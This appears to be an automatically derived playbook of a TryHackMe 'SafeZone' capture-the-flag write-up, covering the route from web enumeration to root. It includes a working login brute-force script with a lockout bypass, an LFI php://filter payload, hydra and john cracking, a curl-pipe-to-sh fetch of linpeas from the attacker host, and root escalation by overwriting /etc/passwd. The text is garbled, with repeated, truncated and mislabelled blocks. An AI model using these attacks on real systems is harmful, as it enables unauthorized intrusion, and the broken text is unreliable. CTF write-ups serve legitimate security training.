# SafeZone

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DDC50524D6DDF0F2`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/SafeZone/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/SafeZone/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe SafeZone room, you'll learn: Enumeration, Local File Inclusion (LFI) and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Concept

Welcome to my another writeup! In this TryHackMe SafeZone room, you'll learn: Enumeration, Local File Inclusion (LFI) and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Objective

Reproduce the documented solution for SafeZone and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- HTTP on Port 80
- HTTP on Port 80 (command 2)
- HTTP on Port 80 (command 3)

## Tools

nmap, gobuster, ffuf, dirb, curl, wget, socat, python, file, john, hydra, openssl, dig

## Phases

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 2 ports are opened: Open Ports | Service 22 | OpenSSH 7.6p1 Ubuntu 80 | Apache httpd 2.4.29 ((Ubuntu))

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# export RHOSTS={target_ip}
                                                                                                           
┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 306acd1b0c69a13b6c52f12293e0ad16 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDIZwg1Xg+/teSBsAyVem1Ovp/oFv0mR+IX+4/qdmqRNPhah+L7o7OJvxd9wKXci4wKKybo403rgpj9hTpAKC3JkYM9q/7p0fMcmf/gHTZIkPV/kC2Lk9RRNyYKPBTGgkyHQI5fBbbxLAIqLfScgIU3O+4EAi2DIVohjToPrrSlRF5BYgb/SGeQ0PF7xlkHLKQJb7jMAWztiCsemGP+6FSCJlw0DHHry8L41pxAaDOSGHkbIGQBZtumflUEBuyDE86aWEKJmTuMHrUAbxdwq4NEisQeGuy2Dp56U0dHk1r3gT600LDeJbgfwPX9QJjvR69+/wnFXPrscHxw1avI3tS3
|   256 84f4df873aedf2d63f50396013401f4c (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2V

### analysis: HTTP on Port 80

Adding a new host to /etc/hosts: (Optional, but it's a good practice to do so.) Home page: Pretty empty. Let's fire up gobuster to enumerate hidden directories and files: /note.txt: Hmm. The admin's password is in /home/files/pass.txt. /index.php: A login page. We can try to guess admin's password, like admin:admin: 2 attempts remaining. Maybe it's a brute force protection? Since we also found /register.php, let's register an account: Then login as the newly created user: Hmm... Our username is

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# echo "$RHOSTS safezone.thm" >> /etc/hosts

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# gobuster dir -u http://safezone.thm/ -w /usr/share/wordlists/dirb/common.txt -t 100 -x txt,bak,html,php
[...]
/dashboard.php        (Status: 302) [Size: 922] [--> index.php]
/detail.php           (Status: 302) [Size: 1103] [--> index.php]
/index.html           (Status: 200) [Size: 503]
/index.php            (Status: 200) [Size: 2372]
/logout.php           (Status: 200) [Size: 54]
/news.php             (Status: 302) [Size: 922] [--> index.php]
/note.txt             (Status: 200) [Size: 121]
/register.php         (Status: 200) [Size: 2334]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# gobuster dir -u http://safezone.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 100 
[...]
/~files               (Status: 301) [Size: 313] [--> http://safezone.thm/~files/]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# gobuster dir -u http://safezone.thm/~files/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 100
[...]
/.bashrc              (Status: 200) [Size: 3771]
[...]
/.gnupg               (Status: 301) [Size: 320] [--> http://safezone.thm/~files/.gnupg/]
/.htacess             (Status: 403) [S

### analysis: HTTP on Port 80 (command 2)

Adding a new host to /etc/hosts: (Optional, but it's a good practice to do so.) Home page: Pretty empty. Let's fire up gobuster to enumerate hidden directories and files: /note.txt: Hmm. The admin's password is in /home/files/pass.txt. /index.php: A login page. We can try to guess admin's password, like admin:admin: 2 attempts remaining. Maybe it's a brute force protection? Since we also found /register.php, let's register an account: Then login as the newly created user: Hmm... Our username is

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# curl http://safezone.thm/note.txt   
Message from admin :-

		I can't remember my password always , that's why I have saved it in /home/files/pass.txt file .

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# gobuster dir -u http://safezone.thm/ -w /usr/share/wordlists/dirb/common.txt -t 100 -x txt,bak,html,php
[...]
/dashboard.php        (Status: 302) [Size: 922] [--> index.php]
/detail.php           (Status: 302) [Size: 1103] [--> index.php]
/index.html           (Status: 200) [Size: 503]
/index.php            (Status: 200) [Size: 2372]
/logout.php           (Status: 200) [Size: 54]
/news.php             (Status: 302) [Size: 922] [--> index.php]
/note.txt             (Status: 200) [Size: 121]
/register.php         (Status: 200) [Size: 2334]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# gobuster dir -u http://safezone.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 100 
[...]
/~files               (Status: 301) [Size: 313] [--> http://safezone.thm/~files/]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# gobuster dir -u http://safezone.thm/~files/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 100
[...]
/.bashrc              (Status: 200) [Size: 3771]
[...]
/.gnupg               (Status: 301) [Size: 320] [--> http://safezone.thm/~files/.gnupg/]
/.htacess             (Status: 403) [S

### analysis: HTTP on Port 80 (command 3)

Adding a new host to /etc/hosts: (Optional, but it's a good practice to do so.) Home page: Pretty empty. Let's fire up gobuster to enumerate hidden directories and files: /note.txt: Hmm. The admin's password is in /home/files/pass.txt. /index.php: A login page. We can try to guess admin's password, like admin:admin: 2 attempts remaining. Maybe it's a brute force protection? Since we also found /register.php, let's register an account: Then login as the newly created user: Hmm... Our username is

Documented artifact:

Find out who you are :) You can't access this feature!'

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# gobuster dir -u http://safezone.thm/ -w /usr/share/wordlists/dirb/common.txt -t 100 -x txt,bak,html,php
[...]
/dashboard.php        (Status: 302) [Size: 922] [--> index.php]
/detail.php           (Status: 302) [Size: 1103] [--> index.php]
/index.html           (Status: 200) [Size: 503]
/index.php            (Status: 200) [Size: 2372]
/logout.php           (Status: 200) [Size: 54]
/news.php             (Status: 302) [Size: 922] [--> index.php]
/note.txt             (Status: 200) [Size: 121]
/register.php         (Status: 200) [Size: 2334]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# gobuster dir -u http://safezone.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 100 
[...]
/~files               (Status: 301) [Size: 313] [--> http://safezone.thm/~files/]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# gobuster dir -u http://safezone.thm/~files/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 100
[...]
/.bashrc              (Status: 200) [Size: 3771]
[...]
/.gnupg               (Status: 301) [Size: 320] [--> http://safezone.thm/~files/.gnupg/]
/.htacess             (Status: 403) [S

### exploitation: Initial Foothold

After poking around, I found that we can attempt 2 logins fall, then have a successful login will bypass that: Note: If you want to learn more tricks to bypass brute force protection, you can read my PortSwiggers Labs Authentication writeups. Let's write a python script to brute force admin's password! Found it! Let's login as user admin: Boom! We're admin! Let's go to /detail.php: We have access to the /detail.php! Looks like we can run some OS command? details saved in a file, and a null value

```py
#!/usr/bin/env python3
import requests
from threading import Thread
from time import sleep

def sendRequest(url, password):
    loginData = {
        'username': 'admin',
        'password': password,
        'submit': 'Submit'
    } 

    loginRequest = requests.post(url, data=loginData)

    # \r to clean previous line
    print(f'[*] Trying password: <REDACTED_SECRET>', end='\r')

    if 'Please enter valid login details.' not in loginRequest.text:
        print(f'[+] Found valid admin password: <REDACTED_SECRET>')

def main():
    url = 'http://safezone.thm/index.php'
    
    bypassLoginData = {
        'username': 'siunam',
        'password': 'password',
        'submit': 'Submit'
    }
    
    counter = 0

    # Generate number from 00 to 99
    for number in range(99):
        counter += 1
        password = f'<REDACTED_FLAG>admin'

        # Brute force admin's password
        thread = Thread(target=sendRequest, args=(url, password))
        thread.start()
        sleep(0.2)

        # Bypass brute force protection
        if counter == 2:
            requests.post(url, data=bypassLoginData)
            counter = 0

if __name__ == '__main__':
    main()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# python3 bruteforce.py
[+] Found valid admin password: <REDACTED_SECRET>
...
root:x:0:0:root:/root:/bin/bash
[...]
yash:x:1000:1000:yash,,,:/home/yash:/bin/bash
mysql:x:111:116:MySQL Server,,,:/nonexistent:/bin/false
files:x:1001:1001:,,,:/home/files:/bin/bash
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# hydra -l 'files' -P /usr/share/wordlists/rockyou.txt ssh://$RHOSTS
[...]
[STATUS] 176.00 tries/min, 176 tries in 00:01h, 14344223 to do in 1358:22h, 16 active
[STATUS] 112.00 tries/min, 336 tries in 00:03h, 14344063 to do in 2134:32h, 16 active
...
[...HTML code...]
Find out who you are :) ";
echo "";
if($is_admin==="true")
{
echo '';
echo '';
echo '';
echo '

### exploitation: Initial Foothold (command 2)

After poking around, I found that we can attempt 2 logins fall, then have a successful login will bypass that: Note: If you want to learn more tricks to bypass brute force protection, you can read my PortSwiggers Labs Authentication writeups. Let's write a python script to brute force admin's password! Found it! Let's login as user admin: Boom! We're admin! Let's go to /detail.php: We have access to the /detail.php! Looks like we can run some OS command? details saved in a file, and a null value

```bash
/detail.php?page=php://filter/convert.base64-encode/resource=detail.php
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# python3 bruteforce.py
[+] Found valid admin password: <REDACTED_SECRET>
...
root:x:0:0:root:/root:/bin/bash
[...]
yash:x:1000:1000:yash,,,:/home/yash:/bin/bash
mysql:x:111:116:MySQL Server,,,:/nonexistent:/bin/false
files:x:1001:1001:,,,:/home/files:/bin/bash
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# hydra -l 'files' -P /usr/share/wordlists/rockyou.txt ssh://$RHOSTS
[...]
[STATUS] 176.00 tries/min, 176 tries in 00:01h, 14344223 to do in 1358:22h, 16 active
[STATUS] 112.00 tries/min, 336 tries in 00:03h, 14344063 to do in 2134:32h, 16 active
...
[...HTML code...]
Find out who you are :) ";
echo "";
if($is_admin==="true")
{
echo '';
echo '';
echo '';
echo '

### exploitation: Initial Foothold (command 3)

After poking around, I found that we can attempt 2 logins fall, then have a successful login will bypass that: Note: If you want to learn more tricks to bypass brute force protection, you can read my PortSwiggers Labs Authentication writeups. Let's write a python script to brute force admin's password! Found it! Let's login as user admin: Boom! We're admin! Let's go to /detail.php: We have access to the /detail.php! Looks like we can run some OS command? details saved in a file, and a null value

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# base64 -d detail.b64 > detail.php

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# python3 bruteforce.py
[+] Found valid admin password: <REDACTED_SECRET>
...
root:x:0:0:root:/root:/bin/bash
[...]
yash:x:1000:1000:yash,,,:/home/yash:/bin/bash
mysql:x:111:116:MySQL Server,,,:/nonexistent:/bin/false
files:x:1001:1001:,,,:/home/files:/bin/bash
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# hydra -l 'files' -P /usr/share/wordlists/rockyou.txt ssh://$RHOSTS
[...]
[STATUS] 176.00 tries/min, 176 tries in 00:01h, 14344223 to do in 1358:22h, 16 active
[STATUS] 112.00 tries/min, 336 tries in 00:03h, 14344063 to do in 2134:32h, 16 active
...
[...HTML code...]
Find out who you are :) ";
echo "";
if($is_admin==="true")
{
echo '';
echo '';
echo '';
echo '

### analysis: www-data to files

Let's view user files home directory! Oh! That .something#fake_can@be^here file looks sussy: That's a password hash! Let's crack it via john: Cracked! Let's SSH to user files: I'm user files!

Documented artifact:
www-data@safezone:/var/www/html$ cat /home/files/.something#fake_can\@be\^here
files:$6$BUr7qnR3${Redacted}

**Expected:** www-data@safezone:/var/www/html$ ls -lah /home/files
total 40K
drwxrwxrwx 5 files files 4.0K Mar 29  2021  .
drwxr-xr-x 4 root  root  4.0K Jan 29  2021  ..
-rw------- 1 files files    0 Mar 29  2021  .bash_history
-rw-r--r-- 1 files files  220 Jan 29  2021  .bash_logout
-rw-r--r-- 1 files files 3.7K Jan 29  2021  .bashrc
drwx------ 2 files files 4.0K Jan 29  2021  .cache
drwx------ 3 files files 4.0K Jan 29  2021  .gnupg
drwxrwxr-x 3 files files 4.0K Jan 30  2021  .local
-rw-r--r-- 1 files files  807 Jan 29  2021  .profile
-rw-r--r-- 1 root  root   105 Jan 29  2021 '.something#fake_can@be^here'
-rwxrwxrwx 1 root  root   112 Jan 29  2021  pass.txt
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt files.hash        
[...]
{Redacted}            (files)
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# ssh files@$RHOSTS
files@{target_ip}'s password: 
<REDACTED_SECRET>
files@safezone:~$ whoami;hostname;id;ip a
files
safezone
uid=1001(files) gid=1001(files) groups=1001(files)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope

### analysis: files to yash

Let's enumerate! Sudo permission: As you can see, we can run /usr/bin/id as user yash without password! But looks like we can't escalate to yash via that: LinPEAS: Kernel exploit... Probably not the intended way to escalate to root. Listening port: We can see there are 2 services running in localhost. MySQL (Port 3306) and an unknown service (Port 8000). Let's dig into that unknown service: Hmm... Let's use port forwarding technique to view the contents of that service. To do so, I'll use chisel

Documented artifact:
files@safezone:~$ sudo -l
Matching Defaults entries for files on safezone:
    env_keep+="LANG LANGUAGE LINGUAS LC_* _XKB_CHARSET", env_keep+="XAPPLRESDIR XFILESEARCHPATH
    XUSERFILESEARCHPATH", secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin,
    mail_badpass

User files may run the following commands on safezone:
    (yash) NOPASSWD: /usr/bin/id

**Expected:** files@safezone:~$ sudo -u yash /usr/bin/id
uid=1000(yash) gid=1000(yash) groups=1000(yash),4(adm),24(cdrom),30(dip),46(plugdev),113(lpadmin),114(sambashare)
...
┌──(root🌸siunam)-[/usr/share/peass/linpeas]
└─# python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

files@safezone:~$ curl -s http://{target_ip}/linpeas.sh | sh
[...]
╔══════════╣ CVEs Check
Vulnerable to CVE-2021-4034

Potentially Vulnerable to CVE-2022-2588
[...]
...
files@safezone:~$ /tmp/chisel client {target_ip}:4444 R:8001:127.0.0.1:8000
2022/12/30 13:38:41 client: Connecting to ws://{target_ip}:4444
2022/12/30 13:38:42 client: Connected (Latency 215.087614ms)
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# nmap -sT -T4 -sC -sV -p8001 127.0.0.1
[...]
PORT     STATE SERVICE VERSION
8001/tcp open  http    nginx 1.14.0 (Ubuntu)
|_http-server-header: nginx/1.14.0 (Ubuntu)
|_http-title: 403 Forbidden
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# gobuster dir -u http://127.0.0.1:8001/ -w /usr/share/wordlists/dirb/big.txt -t 100 php,html
...
www-data@safezone:/var/www/html$ cat /var/log/nginx/access.log
[...]
127.0.0.1 - - [29/Jan/2

### analysis: files to yash (command 2)

Let's enumerate! Sudo permission: As you can see, we can run /usr/bin/id as user yash without password! But looks like we can't escalate to yash via that: LinPEAS: Kernel exploit... Probably not the intended way to escalate to root. Listening port: We can see there are 2 services running in localhost. MySQL (Port 3306) and an unknown service (Port 8000). Let's dig into that unknown service: Hmm... Let's use port forwarding technique to view the contents of that service. To do so, I'll use chisel

Documented artifact:
files@safezone:~$ netstat -tunlp
(Not all processes could be identified, non-owned process info
 will not be shown, you would have to be root to see it all.)
Active Internet connections (only servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name    
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN      -                   
tcp        0      0 {target_ip}:53           0.0.0.0:*               LISTEN      -                   
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.1:8000          0.0.0.0:*               LISTEN      -                   
tcp6       0      0 :::80                   :::*                    LISTEN      -                   
tcp6       0      0 :::22                   :::*                    LISTEN      -                   
udp        0      0 {target_ip}:53           0.0.0.0:*

**Expected:** files@safezone:~$ sudo -u yash /usr/bin/id
uid=1000(yash) gid=1000(yash) groups=1000(yash),4(adm),24(cdrom),30(dip),46(plugdev),113(lpadmin),114(sambashare)
...
┌──(root🌸siunam)-[/usr/share/peass/linpeas]
└─# python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

files@safezone:~$ curl -s http://{target_ip}/linpeas.sh | sh
[...]
╔══════════╣ CVEs Check
Vulnerable to CVE-2021-4034

Potentially Vulnerable to CVE-2022-2588
[...]
...
files@safezone:~$ /tmp/chisel client {target_ip}:4444 R:8001:127.0.0.1:8000
2022/12/30 13:38:41 client: Connecting to ws://{target_ip}:4444
2022/12/30 13:38:42 client: Connected (Latency 215.087614ms)
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# nmap -sT -T4 -sC -sV -p8001 127.0.0.1
[...]
PORT     STATE SERVICE VERSION
8001/tcp open  http    nginx 1.14.0 (Ubuntu)
|_http-server-header: nginx/1.14.0 (Ubuntu)
|_http-title: 403 Forbidden
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# gobuster dir -u http://127.0.0.1:8001/ -w /usr/share/wordlists/dirb/big.txt -t 100 php,html
...
www-data@safezone:/var/www/html$ cat /var/log/nginx/access.log
[...]
127.0.0.1 - - [29/Jan/2

### analysis: files to yash (command 3)

Let's enumerate! Sudo permission: As you can see, we can run /usr/bin/id as user yash without password! But looks like we can't escalate to yash via that: LinPEAS: Kernel exploit... Probably not the intended way to escalate to root. Listening port: We can see there are 2 services running in localhost. MySQL (Port 3306) and an unknown service (Port 8000). Let's dig into that unknown service: Hmm... Let's use port forwarding technique to view the contents of that service. To do so, I'll use chisel

Documented artifact:
files@safezone:~$ curl http://127.0.0.1:8000/

403 Forbidden

403 Forbidden
nginx/1.14.0 (Ubuntu)

**Expected:** files@safezone:~$ sudo -u yash /usr/bin/id
uid=1000(yash) gid=1000(yash) groups=1000(yash),4(adm),24(cdrom),30(dip),46(plugdev),113(lpadmin),114(sambashare)
...
┌──(root🌸siunam)-[/usr/share/peass/linpeas]
└─# python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

files@safezone:~$ curl -s http://{target_ip}/linpeas.sh | sh
[...]
╔══════════╣ CVEs Check
Vulnerable to CVE-2021-4034

Potentially Vulnerable to CVE-2022-2588
[...]
...
files@safezone:~$ /tmp/chisel client {target_ip}:4444 R:8001:127.0.0.1:8000
2022/12/30 13:38:41 client: Connecting to ws://{target_ip}:4444
2022/12/30 13:38:42 client: Connected (Latency 215.087614ms)
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# nmap -sT -T4 -sC -sV -p8001 127.0.0.1
[...]
PORT     STATE SERVICE VERSION
8001/tcp open  http    nginx 1.14.0 (Ubuntu)
|_http-server-header: nginx/1.14.0 (Ubuntu)
|_http-title: 403 Forbidden
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# gobuster dir -u http://127.0.0.1:8001/ -w /usr/share/wordlists/dirb/big.txt -t 100 php,html
...
www-data@safezone:/var/www/html$ cat /var/log/nginx/access.log
[...]
127.0.0.1 - - [29/Jan/2

### analysis: yash to root

Sudo permission: We can run /usr/bin/python3 /root/bk.py as root without password! Got ya, I see your trick. This bk.py is basically copying file to a new place. Now, what if I copy a malicious passwd file, and then override the original /etc/passwd? Generate passwd's password hash: Create a malicious passwd file In the last line, we added a new user called pwned, with password password, and root privilege. Copy our malicious passwd file to /etc/passwd: <REDACTED_SECRET> it works: Nice! Let's Switch User t

Documented artifact:
yash@safezone:/opt$ sudo -l
Matching Defaults entries for yash on safezone:
    env_keep+="LANG LANGUAGE LINGUAS LC_* _XKB_CHARSET", env_keep+="XAPPLRESDIR
    XFILESEARCHPATH XUSERFILESEARCHPATH",
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin,
    mail_badpass

User yash may run the following commands on safezone:
    (root) NOPASSWD: /usr/bin/python3 /root/bk.py

**Expected:** yash@safezone:/opt$ ls -lah /tmp
[...]
-rw-r--r--  1 root  root  1.7K Dec 30 14:08 passwd.bak
...
yash@safezone:/opt$ cat /tmp/passwd.bak  
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
[...]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/SafeZone]
└─# openssl passwd password
$1$TBtvdgJG$guxWNCxXjIE4ATrmP2pIE1
...
yash@safezone:/opt$ cd /dev/shm
yash@safezone:/dev/shm$ nano passwd 
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/li

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/SafeZone/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/SafeZone/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
